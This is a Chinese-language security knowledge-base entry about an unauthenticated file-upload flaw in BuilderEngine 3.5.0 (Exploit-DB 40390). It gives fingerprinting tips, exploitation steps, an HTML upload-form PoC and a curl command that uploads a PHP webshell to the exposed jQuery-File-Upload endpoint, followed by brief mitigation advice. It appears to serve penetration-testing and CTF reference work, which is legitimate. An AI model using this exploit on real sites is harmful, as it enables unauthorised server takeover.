---
id: web-generic-file-upload-buildengine-elfinder-jquery-file-upload-unauth-webshell
title: BuilderEngine 3.5.0 未授权文件上传（Exploit-DB 40390）：主题插件目录下 jquery-file-upload 的 server/php 上传端直接收 files[]，响应 JSON 的 url 即 /files/ 下的 webshell 路径
type: scenario
domain: web
path: web/generic/file-upload
technique: buildengine-elfinder-jquery-file-upload-unauth-webshell
tags:
- web
- file-upload
- buildengine
- elfinder
- jquery-file-upload
- unauth
- webshell
- rce
- cms
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
affected_versions: 'BuilderEngine 3.5.0（Exploit-DB 40390 标题与 exploit 头部标注 Version: 3.5.0）'
verification:
  verified_by: V1375
  verified_at: '2026-12-18T19:09:43+08:00'
  notes: 已对照原文与截图（EDB 40390 页、上传响应 JSON、上传表单 action/files[]）核对；affected_versions 为原文截图 exploit 头部 Version 3.5.0，保留；dedup 仅自身重复，related 非同链
url: /docs/web/generic/file-upload/web-generic-file-upload-buildengine-elfinder-jquery-file-upload-unauth-webshell/
draft: false
kb_aliases:
- BuilderEngine 任意文件上传
- BuilderEngine 3.5.0 RCE
- elFinder 2.0 RCE
- EDB 40390
- BuilderEngine elFinder
- themes/dashboard jquery-file-upload
- BuilderEngine getshell
---

## 一句话结论

BuilderEngine 3.5.0 的 dashboard 主题把 elFinder 2.0 / jQuery-File-Upload 的上传端原样放在 Web 目录下（`/themes/dashboard/assets/plugins/jquery-file-upload/server/php/`），无需认证即可 multipart POST `files[]` 上传任意 `.php`；响应 JSON 直接回显落地 `url`（本例 `http://<target>/files/t.php`），访问即得 webshell（Exploit-DB 40390）。

## 原理

- BuilderEngine CMS 的主题插件目录里带着 jQuery-File-Upload 的 PHP 上传示例（`server/php/`）；该上传端不校验认证与扩展名（jQuery-File-Upload 9.22.0 之前的默认行为），上传文件被写到 Web 可访问的 `/files/` 目录并被 PHP 解析。
- Exploit-DB 40390 的标题为「BuilderEngine 3.5.0 Remote Code Execution via elFinder 2.0」（作者 metanubix，2016-09-19，Platform PHP，Version 3.5.0，CVE 一栏 N/A），即从该上传端点拿任意文件上传。
- 指纹：`license.txt` 的版权行 `Copyright (c) 2012 - 2015 BuilderEngine / Radian Enterprise Systems Limited` 可直接认出 BuilderEngine；robots.txt（如 `Disallow: Hackers`）与目录扫描结果可作旁证。
- 上传成功的响应为 JSON 数组，`files[0].url` 是 shell 地址，`files[0].deleteUrl` 指回 `.../jquery-file-upload/server/php/?file=t.php`：
  `{"files":[{"name":"t.php","size":30,"type":"application/octet-stream","url":"http://<target>/files/t.php","deleteUrl":"http://<target>/themes/dashboard/assets/plugins/jquery-file-upload/server/php/?file=t.php","deleteType":"DELETE"}]}`

## 触发条件

- 目标为 BuilderEngine 3.5.0（或同结构站点，dashboard 主题下带 `jquery-file-upload/server/php` 上传端）。
- 上传端点可从外网匿名访问。
- 上传目录 `/files/` 位于 Web 根下且 PHP 可被解析执行。

## 利用步骤

1. 访问 `license.txt` 看到 BuilderEngine 版权 → 搜「BuilderEngine exp」找到 Exploit-DB 40390（BuilderEngine 3.5.0 任意文件上传）。
2. 把 exploit 中的 action 改成靶机地址，构造上传表单（`files[]` 字段）。
3. 上传一个 PHP webshell；从响应 JSON 的 `url` 取 shell 路径（本例 `http://<target>/files/t.php`）。
4. 访问/连接 `/files/t.php` 执行命令（原文用菜刀连接，随后 `find / -name flag.txt`）。

## PoC

```html
<html>
<body>
<form method="post" action="http://<target>/themes/dashboard/assets/plugins/jquery-file-upload/server/php/" enctype="multipart/form-data">
    <input type="file" name="files[]" />
    <input type="submit" value="send" />
</form>
</body>
</html>
```

等价 curl 示意：

```bash
curl -F 'files[]=@t.php' http://<target>/themes/dashboard/assets/plugins/jquery-file-upload/server/php/
# 响应 JSON 的 files[0].url 即 shell 地址
```

## 变体与关联

- 关联：[[web-generic-file-upload-jquery-file-upload-htaccess-guard-invalid-unauth-upload]]（同一 jQuery-File-Upload 上传端的通用面：.htaccess 防护失效即 RCE，CVE-2018-9206）、[[web-php-rce-elfinder-cve-2021-32682-archive-name-zip-tt-command]]、[[web-php-rce-elfinder-imgrotate-filename-command-injection]]（elFinder 的其它命令注入面）。
- 变体：同类 CMS 把 `jquery-file-upload/server/php` 留在主题/插件目录的站点，可直接按同一路径探测；若上传目录带 `.htaccess` 防护则看 AllowOverride/容器。

## 检测与防御

- 升级/替换 BuilderEngine，或删除、下线 `themes/dashboard/assets/plugins/jquery-file-upload/server/php` 等示例上传端。
- Web 层禁止上传目录解析 PHP（或把上传目录移出 Web 根），并在 WAF/日志中审计该路径的匿名 POST 与 `/files/` 下新增的 `.php` 文件。
